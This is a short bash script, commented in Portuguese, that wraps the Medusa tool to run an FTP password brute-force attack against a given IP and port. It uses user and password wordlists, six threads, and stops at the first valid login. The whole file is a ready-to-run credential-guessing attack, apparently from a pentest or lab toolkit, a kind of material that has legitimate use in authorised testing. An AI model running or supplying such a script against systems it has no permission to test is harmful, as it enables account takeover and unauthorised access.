#!/bin/bash
# medusa_ftp.sh
# Uso: medusa_ftp.sh <TARGET_IP> <PORT>
if [ "$#" -lt 1 ]; then
  echo "Uso: $0 <TARGET_IP> [PORT]"
  exit 1
fi
TARGET=$1
PORT=${2:-21}
WL_USERS="../wordlists/users.txt"
WL_PASS="../wordlists/passwords.txt"

echo "[*] Iniciando brute-force FTP com Medusa contra ${TARGET}:${PORT}"
echo "[*] Usuários: ${WL_USERS} | Senhas: ${WL_PASS}"
medusa -h ${TARGET} -U ${WL_USERS} -P ${WL_PASS} -M ftp -n ${PORT} -t 6 -f

# -t 6 threads, -f parar no primeiro sucesso
